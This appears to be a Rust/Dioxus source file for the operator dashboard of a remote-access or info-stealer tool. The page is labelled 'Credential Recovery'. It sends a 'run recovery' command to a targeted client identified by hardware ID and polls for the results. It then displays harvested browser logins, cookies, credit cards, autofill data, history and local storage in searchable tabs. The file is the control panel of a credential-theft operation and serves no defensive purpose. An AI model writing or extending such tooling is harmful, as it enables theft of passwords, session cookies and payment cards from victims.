pub mod icons;
pub mod tables;
pub mod utils;

use dioxus::prelude::*;
use lucide_dioxus::*;
use shared::models::recovery::*;
use shared::models::recovery::History as BrowserHistory;
use crate::auth_state::AuthState;
use tables::*;

#[component]
pub fn Recovery(hwid: String) -> Element {
    let auth = use_context::<AuthState>();

    let mut is_loading = use_signal(|| false);
    let mut search_query = use_signal(String::new);
    let mut active_tab = use_signal(|| "logins".to_string());
    let mut last_scan_time = use_signal(|| None::<String>);

    let mut credentials = use_signal(Vec::<Credential>::new);
    let mut cookies = use_signal(Vec::<Cookie>::new);
    let mut credit_cards = use_signal(Vec::<CreditCard>::new);
    let mut autofill = use_signal(Vec::<Autofill>::new);
    let mut history = use_signal(Vec::<BrowserHistory>::new);
    let mut bookmarks = use_signal(Vec::<Bookmark>::new);
    let mut downloads = use_signal(Vec::<Download>::new);
    let mut extensions = use_signal(Vec::<Extension>::new);
    let mut local_storage = use_signal(Vec::<LocalStorage>::new);

    use_effect({
        let hwid = hwid.clone();
        let auth = auth.clone();
        move || {
            let hwid = hwid.clone();
            let api_url = AuthState::api_url();
            let token = auth.token.read().clone().unwrap_or_default();
            spawn(async move {
                let client = reqwest::Client::new();
                if let Ok(resp) = client
                    .get(format!("{}/api/clients/{}/results?plugin_id=13", api_url, hwid))
                    .header("Authorization", format!("Bearer {}", token))
                    .send()
                    .await
                {
                    if let Ok(res) = resp.json::<shared::models::task::TaskResult>().await {
                        last_scan_time.set(Some(res.created_at));
                        if let Some(data) = res.data {
                            if let Ok(rec_resp) = serde_json::from_value::<RecoveryResponse>(data.clone()) {
                                match rec_resp {
                                    RecoveryResponse::Data { credentials: creds, cookies: cks, credit_cards: ccs, autofill: af, history: hs, bookmarks: bm, downloads: dl, extensions: ex, local_storage: ls } => {
                                        credentials.set(creds);
                                        cookies.set(cks);
                                        credit_cards.set(ccs);
                                        autofill.set(af);
                                        history.set(hs);
                                        bookmarks.set(bm);
                                        downloads.set(dl);
                                        extensions.set(ex);
                                        local_storage.set(ls);
                                    }
                                    RecoveryResponse::Error(err) => {
                                        tracing::error!("Recovery error: {}", err);
                                    }
                                }
                            }
                        }
                    }
                }
            });
        }
    });

    use_future({
        let hwid = hwid.clone();
        let auth = auth.clone();
        move || {
            let api_url = AuthState::api_url();
            let token = auth.token.read().clone().unwrap_or_default();
            let poll_hwid = hwid.clone();
            async move {
                let client = reqwest::Client::new();
                let mut last_processed_time = last_scan_time();
                loop {
                    crate::sleep(std::time::Duration::from_secs(3)).await;
                    if let Ok(resp) = client
                        .get(format!("{}/api/clients/{}/results?plugin_id=13", api_url, poll_hwid))
                        .header("Authorization", format!("Bearer {}", token))
                        .send()
                        .await
                    {
                        if let Ok(res) = resp.json::<shared::models::task::TaskResult>().await {
                            if Some(res.created_at.clone()) != last_processed_time {
                                last_processed_time = Some(res.created_at.clone());
                                last_scan_time.set(Some(res.created_at));
                                is_loading.set(false);
                                if let Some(data) = res.data {
                                    if let Ok(rec_resp) = serde_json::from_value::<RecoveryResponse>(data.clone()) {
                                        match rec_resp {
                                            RecoveryResponse::Data { credentials: creds, cookies: cks, credit_cards: ccs, autofill: af, history: hs, bookmarks: bm, downloads: dl, extensions: ex, local_storage: ls } => {
                                                credentials.set(creds);
                                                cookies.set(cks);
                                                credit_cards.set(ccs);
                                                autofill.set(af);
                                                history.set(hs);
                                                bookmarks.set(bm);
                                                downloads.set(dl);
                                                extensions.set(ex);
                                                local_storage.set(ls);
                                            }
                                            RecoveryResponse::Error(_) => {}
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    });

    let handle_scan = {
        let hwid = hwid.clone();
        let api_url = AuthState::api_url();
        let auth = auth.clone();
        move |_: Event<MouseData>| {
            if is_loading() { return; }
            is_loading.set(true);
            let hwid = hwid.clone();
            let api_url = api_url.clone();
            let auth = auth.clone();
            spawn(async move {
                if let Some(client) = auth.api_client() {
                    let req = shared::models::shell::ShellRequest {
                        shell: shared::models::shell::ShellType::Cmd,
                        command: "run recovery".to_string(),
                    };
                    let _ = client
                        .post(format!("{}/api/clients/{}/execute", api_url, hwid))
                        .json(&req)
                        .send()
                        .await;
                }
            });
        }
    };

    let total_count = credentials().len() + cookies().len() + credit_cards().len() + autofill().len() + history().len() + bookmarks().len() + downloads().len() + extensions().len() + local_storage().len();

    rsx! {
        style {
            ".dashboard-container {{ padding: 2rem; color: var(--text); height: 100vh; overflow-y: hidden; display: flex; flex-direction: column; }}"
            ".glass-panel {{ background: rgba(15, 23, 42, 0.4); backdrop-filter: blur(12px); border: 1px solid var(--border); border-radius: 12px; overflow: hidden; }}"
            ".header-section {{ display: flex; justify-content: space-between; align-items: center; margin-bottom: 2rem; }}"
            ".action-btn {{ padding: 0.5rem 1rem; border-radius: 8px; font-weight: 500; font-size: 0.9rem; cursor: pointer; transition: all 0.2s; display: inline-flex; align-items: center; gap: 8px; border: none; }}"
            ".btn-primary {{ background: var(--accent); color: white; }}"
            ".btn-primary:hover {{ filter: brightness(1.1); box-shadow: 0 0 15px var(--accent-glow); }}"
            ".btn-primary:disabled {{ opacity: 0.5; cursor: not-allowed; }}"
            ".search-container {{ position: relative; margin-bottom: 1.5rem; display: flex; align-items: center; }}"
            ".search-input {{ width: 100%; padding: 0.75rem 1rem 0.75rem 2.5rem; border-radius: 8px; background: rgba(0,0,0,0.2); border: 1px solid var(--border); color: var(--text); outline: none; transition: all 0.2s; }}"
            ".search-input:focus {{ border-color: var(--accent); box-shadow: 0 0 0 2px var(--accent-glow); }}"
            ".search-icon {{ position: absolute; left: 0.75rem; color: var(--text-muted); pointer-events: none; }}"
            ".tabs-container {{ display: flex; gap: 0.5rem; margin-bottom: 1.5rem; overflow-x: auto; padding-bottom: 0.5rem; scrollbar-width: none; }}"
            ".tabs-container::-webkit-scrollbar {{ display: none; }}"
            ".tab-btn {{ padding: 0.6rem 1.2rem; border-radius: 8px; font-weight: 500; font-size: 0.9rem; cursor: pointer; transition: all 0.2s; border: 1px solid transparent; background: transparent; color: var(--text-muted); display: inline-flex; align-items: center; gap: 8px; white-space: nowrap; }}"
            ".tab-btn:hover {{ background: rgba(255,255,255,0.05); color: var(--text); }}"
            ".tab-btn.active {{ background: rgba(15, 23, 42, 0.6); color: var(--accent); border-color: var(--border); }}"
            ".tab-badge {{ background: rgba(0,0,0,0.3); padding: 2px 6px; border-radius: 12px; font-size: 0.75rem; font-weight: 600; }}"
            ".tab-badge.active {{ background: var(--accent-glow); color: var(--accent); }}"
            ".premium-table {{ flex: 1; display: flex; flex-direction: column; overflow: hidden; position: relative; }}"
            ".premium-table-header {{ background: rgba(0,0,0,0.2); border-bottom: 1px solid var(--border); font-size: 0.85rem; font-weight: 600; color: var(--text-muted); text-transform: uppercase; letter-spacing: 0.05em; }}"
            ".credential-row {{ border-bottom: 1px solid rgba(255,255,255,0.05); transition: background 0.2s; }}"
            ".credential-row:hover {{ background: rgba(255,255,255,0.02); }}"
            ".copy-btn:hover {{ color: var(--text) !important; }}"
            ".reveal-btn:hover {{ color: var(--text) !important; }}"
            "@keyframes premium-spin {{ 0% {{ transform: rotate(0deg); }} 100% {{ transform: rotate(360deg); }} }}"
            "@keyframes premium-progress-bar {{ 0% {{ left: -40%; }} 100% {{ left: 100%; }} }}"
            "@keyframes premium-fade {{ 0%, 100% {{ opacity: 0.4; }} 50% {{ opacity: 0.95; }} }}"
        }

        div { class: "dashboard-container",
            // Header
            div { class: "header-section",
                div {
                    h1 { style: "margin: 0; font-size: 1.8rem; font-weight: 700; display: flex; align-items: center; gap: 12px;",
                        span { style: "color: var(--accent);", Shield { size: 28 } }
                        "Credential Recovery"
                    }
                    div { style: "display: flex; align-items: center; gap: 12px; margin-top: 8px;",
                        p { style: "margin: 0; color: var(--text-muted); font-size: 0.95rem;",
                            "Target: "
                            span { style: "font-family: monospace; color: var(--text);", "{hwid}" }
                        }
                        span { style: "color: var(--border);", "|" }
                        p { style: "margin: 0; color: var(--text-muted); font-size: 0.95rem; display: flex; align-items: center; gap: 6px;",
                            if is_loading() {
                                span { style: "display: inline-block; width: 8px; height: 8px; border-radius: 50%; background: var(--warning); box-shadow: 0 0 8px var(--warning); class: animate-pulse;" }
                                "Status: Scanning..."
                            } else {
                                span { style: "display: inline-block; width: 8px; height: 8px; border-radius: 50%; background: #34d399; box-shadow: 0 0 8px #34d399;" }
                                "Status: Idle"
                            }
                        }
                    }
                }
                div { style: "display: flex; align-items: center; gap: 16px;",
                    div { style: "text-align: right;",
                        div { style: "font-size: 1.5rem; font-weight: 700; color: var(--accent);", "{total_count}" }
                        div { style: "font-size: 0.8rem; color: var(--text-muted); text-transform: uppercase; letter-spacing: 0.05em;", "Total Extracted" }
                    }
                    button {
                        class: "action-btn btn-primary",
                        disabled: is_loading(),
                        onclick: handle_scan,
                        if is_loading() {
                            div {
                                style: "position: relative; width: 14px; height: 14px; display: inline-block; margin-right: 6px;",
                                div {
                                    style: "position: absolute; width: 100%; height: 100%; border: 1.5px solid rgba(255, 123, 36, 0.1); border-top-color: var(--accent); border-radius: 50%; animation: premium-spin 0.8s infinite linear; box-shadow: 0 0 6px var(--accent);"
                                }
                            }
                            "Scanning..."
                        } else {
                            MonitorPlay { size: 18 }
                            "Execute Recovery Scan"
                        }
                    }
                }
            }

            // Search Bar
            div { class: "search-container",
                span { class: "search-icon", Search { size: 18 } }
                input {
                    class: "search-input",
                    placeholder: "Search credentials, URLs, browsers, values...",
                    value: "{search_query}",
                    oninput: move |e| search_query.set(e.value()),
                }
            }

            // Tabs
            div { class: "tabs-container",
                button {
                    class: if active_tab() == "logins" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("logins".to_string()),
                    Key { size: 16 }
                    "Logins"
                    span { class: if active_tab() == "logins" { "tab-badge active" } else { "tab-badge" }, "{credentials().len()}" }
                }
                button {
                    class: if active_tab() == "cookies" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("cookies".to_string()),
                    lucide_dioxus::Cookie { size: 16 }
                    "Cookies"
                    span { class: if active_tab() == "cookies" { "tab-badge active" } else { "tab-badge" }, "{cookies().len()}" }
                }
                button {
                    class: if active_tab() == "cards" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("cards".to_string()),
                    lucide_dioxus::CreditCard { size: 16 }
                    "Credit Cards"
                    span { class: if active_tab() == "cards" { "tab-badge active" } else { "tab-badge" }, "{credit_cards().len()}" }
                }
                button {
                    class: if active_tab() == "autofill" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("autofill".to_string()),
                    FileText { size: 16 }
                    "Autofill"
                    span { class: if active_tab() == "autofill" { "tab-badge active" } else { "tab-badge" }, "{autofill().len()}" }
                }
                button {
                    class: if active_tab() == "history" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("history".to_string()),
                    Clock { size: 16 }
                    "History"
                    span { class: if active_tab() == "history" { "tab-badge active" } else { "tab-badge" }, "{history().len()}" }
                }
                button {
                    class: if active_tab() == "bookmarks" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("bookmarks".to_string()),
                    lucide_dioxus::Bookmark { size: 16 }
                    "Bookmarks"
                    span { class: if active_tab() == "bookmarks" { "tab-badge active" } else { "tab-badge" }, "{bookmarks().len()}" }
                }
                button {
                    class: if active_tab() == "downloads" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("downloads".to_string()),
                    lucide_dioxus::Download { size: 16 }
                    "Downloads"
                    span { class: if active_tab() == "downloads" { "tab-badge active" } else { "tab-badge" }, "{downloads().len()}" }
                }
                button {
                    class: if active_tab() == "extensions" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("extensions".to_string()),
                    Puzzle { size: 16 }
                    "Extensions"
                    span { class: if active_tab() == "extensions" { "tab-badge active" } else { "tab-badge" }, "{extensions().len()}" }
                }
                button {
                    class: if active_tab() == "localstorage" { "tab-btn active" } else { "tab-btn" },
                    onclick: move |_| active_tab.set("localstorage".to_string()),
                    Database { size: 16 }
                    "Local Storage"
                    span { class: if active_tab() == "localstorage" { "tab-badge active" } else { "tab-badge" }, "{local_storage().len()}" }
                }
            }

            // Tab Content
            div { class: "premium-table glass-panel",
                if is_loading() {
                    // Beautiful sliding glowing indicator at the top of the table
                    div {
                        class: "absolute top-0 left-0 right-0 h-[3px] z-10 overflow-hidden",
                        style: "background: rgba(255, 123, 36, 0.05);",
                        div {
                            class: "h-full bg-gradient-to-r from-transparent via-[var(--accent)] to-transparent",
                            style: "width: 40%; position: absolute; animation: premium-progress-bar 1.4s infinite linear; box-shadow: 0 0 8px var(--accent);",
                        }
                    }
                }
                if active_tab() == "logins" {
                    LoginsTable { data: credentials, search_query: search_query, is_loading: is_loading }
                } else if active_tab() == "cookies" {
                    CookiesTable { data: cookies, search_query: search_query, is_loading: is_loading }
                } else if active_tab() == "cards" {
                    CardsTable { data: credit_cards, search_query: search_query, is_loading: is_loading }
                } else if active_tab() == "autofill" {
                    AutofillTable { data: autofill, search_query: search_query, is_loading: is_loading }
                } else if active_tab() == "history" {
                    HistoryTable { data: history, search_query: search_query, is_loading: is_loading }
                } else if active_tab() == "bookmarks" {
                    BookmarksTable { data: bookmarks, search_query: search_query, is_loading: is_loading }
                } else if active_tab() == "downloads" {
                    DownloadsTable { data: downloads, search_query: search_query, is_loading: is_loading }
                } else if active_tab() == "extensions" {
                    ExtensionsTable { data: extensions, search_query: search_query, is_loading: is_loading }
                } else if active_tab() == "localstorage" {
                    LocalStorageTable { data: local_storage, search_query: search_query, is_loading: is_loading }
                }
            }
        }
    }
}
